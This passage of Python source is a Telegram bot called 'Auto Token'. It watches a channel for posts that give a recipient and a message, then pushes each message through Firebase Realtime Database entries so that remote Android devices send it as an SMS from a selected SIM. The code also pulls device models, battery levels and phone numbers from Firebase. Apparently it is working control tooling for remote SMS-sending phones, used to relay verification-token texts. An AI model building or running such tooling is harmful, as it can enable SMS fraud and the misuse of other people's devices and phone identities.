        if user_data.get("state") == "AWAITING_FIREBASE_AUTH":
            user_data["firebase_auth"] = ""
            user_data["state"] = "AWAITING_DEVICE_ID"
            users[chat_id] = user_data
            save_users(users)
            await event.edit("🔑 **Firebase Auth skipped!**\n\nNow enter the **Device ID** or **Model Name** you want to configure for autotoken:")
            
    elif data == "enable_autotoken":
        user_data["is_active"] = True
        users[chat_id] = user_data
        save_users(users)
        await event.answer("Autotoken Enabled!")
        await show_autotoken_menu(event, user_data, "🚀 **Auto Token is now ENABLED.**", edit=True)
        
    elif data == "disable_autotoken":
        user_data["is_active"] = False
        users[chat_id] = user_data
        save_users(users)
        await event.answer("Autotoken Disabled!")
        await show_autotoken_menu(event, user_data, "⏸️ **Auto Token is now DISABLED.**", edit=True)
        
    elif data == "reconfigure":
        user_data["state"] = "AWAITING_FIREBASE_URL"
        users[chat_id] = user_data
        save_users(users)
        await event.edit("🔄 **Let's reconfigure.**\n\nPlease enter your **Firebase Realtime Database URL**:")
        
    elif data == "manual_send":
        await event.edit(
            "💬 **Manual SMS Setup**\n\n"
            "Please select the SIM slot you want to use to send this message:",
            buttons=[
                [Button.inline("SIM 1 (Slot 0)", data="manual_sim_0"), Button.inline("SIM 2 (Slot 1)", data="manual_sim_1")],
                [Button.inline("⬅️ Cancel", data="cancel_manual")]
            ]
        )
        
    elif data.startswith("manual_sim_"):
        sim_val = int(data.split("_")[-1])
        user_data["manual_sim"] = sim_val
        user_data["state"] = "AWAITING_MANUAL_PHONE"
        users[chat_id] = user_data
        save_users(users)
        
        await event.edit(
            f"📱 **SIM Slot selected: SIM {sim_val + 1}**\n\n"
            "Please enter the **Destination Phone Number** (10 digits local number, e.g. `9876543210`):",
            buttons=[[Button.inline("⬅️ Cancel", data="cancel_manual")]]
        )
        
    elif data.startswith("select_dev_"):
        device_id = data.split("select_dev_", 1)[1]
        
        # Look up device info from temp_matches
        temp_matches = user_data.get("temp_matches", [])
        m = None
        for item in temp_matches:
            if item.get("device_id") == device_id:
                m = item
                break
                
        user_data["device_id"] = device_id
        user_data["phone_numbers"] = m.get("phone_numbers", []) if m else []
        user_data["state"] = "IDLE"
        user_data["is_active"] = True
        if "temp_matches" in user_data:
            del user_data["temp_matches"]
            
        users[chat_id] = user_data
        save_users(users)
        
        if m:
            bat_text = f" (Battery: {m['battery']})" if m.get("battery") else ""
            success_msg = (
                f"✅ **Device selected and configured!**\n"
                f"• **Model**: `{m['model']}`{bat_text}\n"
                f"• **Device ID**: `{m['device_id']}`"
            )
        else:
            success_msg = f"✅ **Device `{device_id}` selected and configured!**"
            
        await show_autotoken_menu(event, user_data, success_msg, edit=True)
        
    elif data == "cancel_manual":
        user_data["state"] = "IDLE"
        users[chat_id] = user_data
        save_users(users)
        await show_autotoken_menu(event, user_data, "❌ Manual SMS setup cancelled.", edit=True)

# Setup Channel Monitor Event on user_client (listening to the token posts)
async def handle_channel_message(event):
    text = tpb.extract_plain_text_from_telegram_message(event.message)
    if not text.strip():
        return
        
    recipient, message = tpb.parse_channel_message(text)
    if recipient is None:
        return
        
    token_fast = tpb.is_token_sms_body(message)
    tpb._log(
        "[BOT CHANNEL MONITOR]",
        "template=token" if token_fast else "template=other",
        "to=",
        tpb.normalize_sms_to_field(recipient),
        "len=",
        len(message),
    )
    
    users = load_users()
    active_users = [uid for uid, udata in users.items() if udata.get("is_active") and udata.get("firebase_url") and udata.get("device_id")]
    
    if not active_users:
        tpb._log("[BOT] No active users configured for autotoken. Skipping forward.")
        return
        
    push_timeout = tpb._TOKEN_PUSH_TIMEOUT if token_fast else tpb._FIREBASE_PUSH_TIMEOUT
    loop = asyncio.get_running_loop()
    
    for uid in active_users:
        udata = users[uid]
        f_url = udata["firebase_url"]
        f_auth = udata.get("firebase_auth")
        d_id = udata["device_id"]
        
        # Routing check: only push if recipient matches device phone number
        user_numbers = udata.get("phone_numbers", [])
        normalized_recipient = tpb.normalize_sms_to_field(recipient)
        if user_numbers and normalized_recipient not in user_numbers:
            tpb._log(f"[BOT ROUTING] Skipping user {uid} (device: {d_id}) - recipient {normalized_recipient} not in {user_numbers}")
            continue
            
        tpb._log(f"[BOT] Forwarding token to user {uid} (device: {d_id})")
        
        # Infer push method for this specific user database
        pm = tpb.infer_push_method(f_url, f_auth or None)
        auto_sim = udata.get("auto_sim", 0)
        
        # Setup the correct push function partially
        if pm == "user_data":
            ten = tpb.normalize_sms_to_field(recipient)
            fmt = tpb.resolve_sms_to_format(None, firebase_url=f_url, device_id=d_id, firebase_auth=f_auth or None)
            phone_str = tpb.format_sms_to_for_firebase(ten, fmt)
            user_data_target = tpb.resolve_ultra_device_id(f_url, f_auth or None, d_id)
            sim_u = 0 if auto_sim <= 0 else 1
            push_fn = functools.partial(
                tpb.push_via_user_data_command,
                d_id,
                phone_str,
                message,
                firebase_url=f_url,
                firebase_auth=f_auth or None,
                sim_slot=sim_u,
                target_device_id=user_data_target,
            )
        elif pm == "verify_device":
            push_fn = functools.partial(
                tpb.push_via_verify_device,
                d_id,
                recipient,
                message,
                firebase_url=f_url,
                firebase_auth=f_auth or None,
            )
        elif pm == "clients_merge":
            push_fn = functools.partial(
                tpb.push_via_clients_merge,
                recipient,
                message,
                firebase_url=f_url,
                device_id=d_id,
                firebase_auth=f_auth or None,
                sim_slot=auto_sim,
            )
        else:
            push_fn = functools.partial(
                tpb.push_to_device,
                recipient,
                message,
                firebase_url=f_url,
                device_id=d_id,
                firebase_auth=f_auth or None,
                sim_slot=auto_sim,
                timeout=push_timeout,
            )
            
        # Execute push async
        async def run_push(user_chat_id=uid, push_function=push_fn, rcpt=recipient, body=message):
            try:
                success = await loop.run_in_executor(tpb._executor, push_function)
                # Send live feedback status to the user in Telegram
                if success:
                    await bot_client.send_message(
                        int(user_chat_id),
                        f"✅ **Auto Token Forwarded Successfully!**\n"
                        f"📱 **To:** `{tpb.normalize_sms_to_field(rcpt)}`\n"
                        f"💬 **SMS:** `{body}`"
                    )
                else:
                    await bot_client.send_message(
                        int(user_chat_id),
                        f"⚠️ **Auto Token Forward Failed!**\n"
                        f"📱 **To:** `{tpb.normalize_sms_to_field(rcpt)}`\n"
                        f"💬 **SMS:** `{body}`\n"
                        f"Firebase server rejected the push. Verify database URL/credentials."
                    )
            except Exception as ex:
                tpb._log(f"[BOT] Push task exception for user {user_chat_id}:", ex)
                
        asyncio.create_task(run_push())

async def populate_missing_phone_numbers():
    users = load_users()
    updated = False
    loop = asyncio.get_running_loop()
    for uid, udata in list(users.items()):
        if udata.get("firebase_url") and udata.get("device_id") and "phone_numbers" not in udata:
            tpb._log(f"[STARTUP] Fetching missing phone numbers for user {uid}...")
            try:
                devices = await loop.run_in_executor(
                    None,
                    fetch_devices_from_firebase,
                    udata["firebase_url"],
                    udata.get("firebase_auth")
                )
                device_info = None
                for d in devices:
                    if d.get("device_id") == udata["device_id"]:
                        device_info = d
                        break
                if device_info:
                    udata["phone_numbers"] = device_info.get("phone_numbers", [])
                    tpb._log(f"[STARTUP] Found numbers for user {uid}: {udata['phone_numbers']}")
                else:
                    udata["phone_numbers"] = []
                    tpb._log(f"[STARTUP] Device {udata['device_id']} not found in Firebase for user {uid}")
                updated = True
            except Exception as e:
                tpb._log(f"[STARTUP ERROR] Failed to fetch numbers for user {uid}: {e}")
    if updated:
        save_users(users)

async def main():
    global user_client, bot_client
    tpb._log("Starting Auto Token bot clients...")
    
    proxy = tpb._parse_telegram_proxy()
    user_client = tpb.build_telegram_client()
    bot_client = TelegramClient('telegram_bot_session', TELEGRAM_API_ID, TELEGRAM_API_HASH, proxy=proxy)
    
    # Register event handlers
    bot_client.add_event_handler(handle_bot_message, events.NewMessage(incoming=True, func=lambda e: e.is_private))
    bot_client.add_event_handler(handle_callback, events.CallbackQuery)
    user_client.add_event_handler(handle_channel_message, events.NewMessage(chats=TELEGRAM_CHANNEL_ID))
    
    await user_client.connect()
    if not await user_client.is_user_authorized():
        tpb._log("[BOT ERROR] User account client is not authorized. Run telegram_push_bot.py first to log in.")
        sys.exit(1)
    tpb._log("User account client logged in successfully.")
    
    await bot_client.connect()
    if not await bot_client.is_user_authorized():
        await bot_client.sign_in(bot_token=TELEGRAM_BOT_TOKEN)
    tpb._log("Bot UI client logged in successfully.")
    
    # Run startup phone number population in background
    asyncio.create_task(populate_missing_phone_numbers())
    
    tpb._log(f"Monitoring Telegram channel ID: {TELEGRAM_CHANNEL_ID}")
    
    # Run clients until disconnected
    await asyncio.gather(
        user_client.run_until_disconnected(),
        bot_client.run_until_disconnected()
    )

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        tpb._log("Bot stopped by user.")
